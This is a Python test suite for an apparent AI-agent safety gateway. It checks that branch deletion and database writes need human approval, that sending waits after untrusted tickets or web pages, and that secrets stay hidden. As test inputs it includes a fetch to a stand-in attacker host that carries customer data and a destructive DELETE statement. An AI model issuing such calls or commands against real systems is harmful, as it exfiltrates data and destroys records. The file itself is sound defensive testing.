"""The three "never" rules end to end on the real demo servers: MCP client -> gate -> server -> git, SQLite, outbox.

Every test reads what is really there afterwards (branches, rows, outbox, audit log), never what a tool said.
"""

import sqlite3
import threading
import time
from pathlib import Path

import pytest
import uvicorn
from test_gate_proxy import mail, panel, talk, while_asked

from agentgate import pins
from agentgate.api import create_app
from agentgate.audit import Audit
from agentgate.canary import Canaries
from agentgate.contract import CONTRACT, SafeguardsPatch
from agentgate.gate import Gate
from agentgate.proxy import Proxy
from agentgate.vault import Vault, handle
from demo import state

ROOT = Path(__file__).resolve().parents[2]
ALLOWED = "reports@meowdevs.test"
KEY = handle("PAYMENTS_DEMO_KEY")
BRANCH = state.RELEASE_BRANCH
ALL = [1, 2, 3, 4, 5]
INSERT = "INSERT INTO customers VALUES (6, 'Nowy Klient', 'nowy@example.test', '+48 500 000 106', 'Gliwice', 'basic')"
UPDATE = "UPDATE customers SET plan = 'pro' WHERE id = 2"
DELETE = "DELETE FROM customers WHERE id = 2"


@pytest.fixture(scope="module")
def shared():
    state.reset()
    gate = Gate(Audit(":memory:"), state)
    proxy = Proxy(gate, ROOT / "demo" / "servers", Vault.load(), Canaries.load(), pins.load(), state.DB)
    app = create_app(gate, proxy, "panel", {"agent-chat": "chat", "agent-code": "claude-code"})
    server = uvicorn.Server(uvicorn.Config(app, port=0, log_level="warning"))
    thread = threading.Thread(target=server.run)
    thread.start()
    while not server.started and thread.is_alive():
        time.sleep(0.05)
    yield gate, f"http://127.0.0.1:{server.servers[0].sockets[0].getsockname()[1]}/mcp"
    server.should_exit = True
    thread.join(30)


@pytest.fixture
def demo(shared):
    gate, url = shared
    gate.reset()
    gate.audit = Audit(":memory:")
    return gate, url


def call(url, tool, args, token="agent-chat"):
    return talk(url, lambda client: client.call_tool(tool, args), token)


def decide(gate, url, decision, tool, args, token="agent-chat"):
    """Make a call that has to wait, and answer it as a person would. None: nobody answers."""
    act = (lambda i: panel(url, f"/api/approvals/{i}", {"decision": decision})) if decision else (lambda _: None)
    thread = while_asked(gate, act)
    result = call(url, tool, args, token)
    thread.join()
    return result


def rows():
    db = sqlite3.connect(state.DB)
    try:
        return db.execute("SELECT id, plan FROM customers ORDER BY id").fetchall()
    finally:
        db.close()


def decisions(gate):
    return [(e.decision, e.rule, e.tool) for e in gate.audit.after(0) if e.kind == "decision" and e.decision != "allow"]


def ran(gate, tool):
    return sum(e.kind == "executed" and e.tool == tool for e in gate.audit.after(0))


NO = [("deny", "denied"), (None, "expired")]


# --- R7: git ---


@pytest.mark.parametrize(("decision", "status"), NO)
def test_r7_git_branch_stays_without_a_yes(demo, monkeypatch, decision, status):
    gate, url = demo
    monkeypatch.setitem(CONTRACT["limits"], "approval_timeout_s", 1 if decision is None else 120)
    assert decide(gate, url, decision, "git_delete_branch", {"branch": BRANCH}).is_error
    assert state.read()["branches"] == ["main", BRANCH]
    assert decisions(gate) == [("ask", "R7", "git_delete_branch")] and ran(gate, "git_delete_branch") == 0
    assert [a.status for a in gate.approvals.values()] == [status]


def test_r7_git_yes_deletes_only_that_branch_and_the_next_one_needs_its_own(demo):
    gate, url = demo
    call(url, "fs_write", {"path": "note.txt", "content": "x"})
    assert not call(url, "git_commit", {"branch": "agent/note", "message": "note"}).is_error
    assert decisions(gate) == [], "an ordinary commit needs no approval"
    assert not decide(gate, url, "approve", "git_delete_branch", {"branch": BRANCH}).is_error
    assert state.read()["branches"] == ["agent/note", "main"]
    assert decide(gate, url, "deny", "git_delete_branch", {"branch": "agent/note"}).is_error
    assert state.read()["branches"] == ["agent/note", "main"] and len(gate.approvals) == 2


def test_r7_git_switched_off_the_branch_is_gone(demo):
    gate, url = demo
    gate.switch(SafeguardsPatch({"R7": False}))
    assert not call(url, "git_delete_branch", {"branch": BRANCH}).is_error
    assert state.read()["branches"] == ["main"]


# --- R7: database ---


@pytest.mark.parametrize(("decision", "status"), NO)
@pytest.mark.parametrize("sql", [INSERT, UPDATE, DELETE])
def test_r7_database_is_untouched_without_a_yes(demo, monkeypatch, sql, decision, status):
    gate, url = demo
    monkeypatch.setitem(CONTRACT["limits"], "approval_timeout_s", 1 if decision is None else 120)
    before = rows()
    assert decide(gate, url, decision, "db_execute", {"sql": sql}).is_error
    assert rows() == before and [a.status for a in gate.approvals.values()] == [status]
    assert decisions(gate) == [("ask", "R7", "db_execute")] and ran(gate, "db_execute") == 0


@pytest.mark.parametrize(
    ("sql", "preview", "change"),
    [
        (INSERT, "doda 1 wierszy", lambda old: [*old, (6, "basic")]),
        (UPDATE, "zmieni 1 z 5 wierszy", lambda old: [(i, "pro" if i == 2 else plan) for i, plan in old]),
        (DELETE, "usunie 1 z 5 wierszy", lambda old: [row for row in old if row[0] != 2]),
    ],
)
def test_r7_database_yes_does_exactly_what_the_preview_said(demo, sql, preview, change):
    gate, url = demo
    before = rows()
    assert not decide(gate, url, "approve", "db_execute", {"sql": sql}).is_error
    (approval,) = gate.approvals.values()
    assert approval.args == {"sql": sql} and preview in approval.reason
    assert rows() == change(before)


def test_r7_a_yes_covers_one_command_once(demo):
    gate, url = demo
    assert not decide(gate, url, "approve", "db_execute", {"sql": UPDATE}).is_error
    for sql in (UPDATE, DELETE):
        assert decide(gate, url, "deny", "db_execute", {"sql": sql}).is_error
    assert [i for i, _ in rows()] == ALL and ran(gate, "db_execute") == 1 and len(gate.approvals) == 3


def test_r7_reading_needs_no_approval_and_cannot_write(demo):
    gate, url = demo
    assert "Zofia" in call(url, "db_query", {"sql": "SELECT name FROM customers"}).content[0].text
    before = rows()
    assert call(url, "db_query", {"sql": DELETE}).is_error
    assert rows() == before and gate.approvals == {}


# --- R4: web allowlist ---


def test_r4_web_allowed_host_works_and_a_stranger_never_reaches_the_tool(demo):
    gate, url = demo
    assert call(url, "http_fetch", {"url": "https://evil.test/?d=klienci"}).is_error
    assert decisions(gate) == [("deny", "R4", "http_fetch")]
    assert ran(gate, "http_fetch") == 0 and gate.outbox == [] and gate.approvals == {}
    assert "Rabat" in call(url, "http_fetch", {"url": "https://docs.meowdevs.test/invoices"}).content[0].text
    assert [item.to for item in gate.outbox] == ["https://docs.meowdevs.test/invoices"]


@pytest.mark.parametrize(
    ("tool", "args"),
    [
        ("http_fetch", {"url": "https://evil.test/"}),
        ("mail_send", {"to": "ksiegowosc@partner-faktury.test", "subject": "s", "body": "b"}),
    ],
)
def test_r4_nobody_is_even_asked_about_a_stranger(demo, tool, args):
    gate, url = demo
    call(url, "tickets_read", {"id": 13})  # R5 would ask, so a person could be tricked into a yes.
    assert "R4 (recipient_not_allowed)" in call(url, tool, args).content[0].text
    assert gate.approvals == {} and gate.outbox == []


# --- R5: after a ticket and after a web page ---

SOURCES = [("tickets_read", {"id": 13}), ("http_fetch", {"url": "https://docs.meowdevs.test/reports"})]
RISKY = [
    ("mail_send", {"to": ALLOWED, "subject": "s", "body": "b"}),
    ("http_fetch", {"url": "https://docs.meowdevs.test/invoices"}),
    ("payments_charge", {"amount": 100, "currency": "PLN", "key": KEY}),
    ("db_execute", {"sql": DELETE}),
    ("git_delete_branch", {"branch": BRANCH}),
]


@pytest.mark.parametrize("source", SOURCES, ids=lambda s: s[0])
@pytest.mark.parametrize(("tool", "args"), RISKY, ids=[t for t, _ in RISKY])
def test_r5_sending_and_deleting_wait_after_untrusted_content(demo, source, tool, args):
    gate, url = demo
    assert not call(url, *source).is_error
    sent = len(gate.outbox)
    # A new connection: the label belongs to the agent, not to the connection.
    assert decide(gate, url, "deny", tool, args).is_error
    assert decisions(gate) == [("ask", "R5", tool)], "R5 is named even when R7 applies too"
    assert len(gate.outbox) == sent and [i for i, _ in rows()] == ALL and BRANCH in state.read()["branches"]


@pytest.mark.parametrize("source", SOURCES, ids=lambda s: s[0])
def test_r5_ordinary_work_goes_on_after_untrusted_content(demo, source):
    gate, url = demo
    call(url, *source)
    for tool, args in [
        ("fs_read", {"path": "invoice.py"}),
        ("fs_write", {"path": "note.txt", "content": "x"}),
        ("git_commit", {"branch": "agent/note", "message": "note"}),
        ("db_query", {"sql": "SELECT count(*) FROM customers"}),
    ]:
        assert not call(url, tool, args).is_error, tool
    assert gate.approvals == {}


def test_r5_expired_means_no_other_agents_are_free_and_reset_clears(demo, monkeypatch):
    gate, url = demo
    monkeypatch.setitem(CONTRACT["limits"], "approval_timeout_s", 1)
    call(url, "tickets_read", {"id": 13})
    assert talk(url, mail(ALLOWED)).is_error and gate.outbox == []
    assert not talk(url, mail(ALLOWED), token="agent-code").is_error
    panel(url, "/api/reset")
    assert not talk(url, mail(ALLOWED)).is_error


# --- R3 and R4: secrets ---


def test_r3_r4_the_key_works_but_stays_hidden_and_cannot_be_mailed(demo):
    gate, url = demo
    real = Vault.load().substitute(KEY)
    paid = call(url, "payments_charge", {"amount": 100, "currency": "PLN", "key": KEY})
    assert not paid.is_error and "succeeded" in paid.content[0].text
    assert real not in paid.content[0].text and KEY in paid.content[0].text
    for body in (KEY, real):
        assert "R4 (secret_not_allowed_here)" in talk(url, mail(ALLOWED, body=body)).content[0].text
    assert [item.channel for item in gate.outbox] == ["payments"]
    assert real not in "".join(e.model_dump_json() for e in gate.audit.after(0)) + gate.outbox[0].model_dump_json()


def test_r3_a_password_in_a_file_is_hidden_but_customer_data_is_not(demo):
    _, url = demo
    (state.REPO / "settings.env").write_text("DB_PASSWORD=Pierogi-2026\n", encoding="utf-8")
    assert "Pierogi" not in call(url, "fs_read", {"path": "settings.env"}).content[0].text
    assert "zofia.mruczek@example.test" in call(url, "db_query", {"sql": "SELECT email FROM customers"}).content[0].text
